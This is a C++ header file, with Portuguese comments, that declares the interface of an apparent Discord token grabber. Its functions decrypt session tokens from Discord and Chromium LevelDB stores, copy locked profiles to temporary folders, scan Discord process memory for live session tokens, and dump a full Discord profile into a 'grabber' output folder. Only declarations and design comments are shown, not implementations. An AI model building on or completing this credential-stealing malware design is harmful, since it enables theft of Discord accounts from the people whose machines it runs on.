// language: C++, file: discord.h
#ifndef DISCORD_H
#define DISCORD_H

#include <string>
#include <vector>

// Le o LevelDB do cliente, decifra o que estiver cifrado e escreve um token por
// linha no arquivo. Devolve quantos tokens validos encontrou.
size_t extract_discord_tokens(const std::wstring& leveldb_path,
                              const std::wstring& local_state_path,
                              const std::wstring& token_file);

// Mesma coisa, mas devolve em memoria (usado pelo comando discord_token).
std::vector<std::string> extract_discord_tokens_mem(
    const std::wstring& leveldb_path, const std::wstring& local_state_path);

// Varre o Discord desktop (stable/ptb/canary) e os navegadores Chromium,
// copiando cada perfil para um temporario antes de abrir — o cliente mantem
// LOCK no LevelDB enquanto roda, e o LevelDB pode guardar token de sessao ja
// encerrada. Devolve os tokens ja decifrados.
std::vector<std::string> read_discord_tokens();

// Estatistica da ultima varredura de memoria: serve para saber se o problema e
// "nao achou" ou "nao conseguiu abrir o processo".
struct discord_memory_stats {
    unsigned long long processes_seen;
    unsigned long long processes_opened;
    unsigned long long processes_denied;
    unsigned long long bytes_read;
    unsigned long long regions_total;
    unsigned long long regions_skipped_type;
    unsigned long long regions_skipped_protect;
    unsigned long long regions_failed;
};
discord_memory_stats last_discord_memory_stats();

// Diagnostico: roda o extrator numa memoria qualquer (auto-teste).
size_t discord_debug_harvest(const char* data, size_t size);
size_t discord_debug_validate(const std::string& token);

// Le a memoria dos processos do Discord: o token da sessao VIVA fica na memoria
// do renderer, nao no LevelDB. E o caminho quando o valor do disco esta velho.
// `budget_mb` limita o total lido (0 = padrao). Nomes vazios = so Discord.
std::vector<std::string> read_discord_memory_tokens(size_t budget_mb);

// Varredura de um processo especifico. Existe para diagnostico e para o teste
// de auto-verificacao (o proprio processo injeta um token e tem que se achar).
std::vector<std::string> read_process_memory_tokens(unsigned long pid,
                                                    size_t budget_mb);

// Coleta completa do perfil do Discord para a pasta de saida do grabber.
size_t grab_discord(const std::wstring& out_dir);

#endif
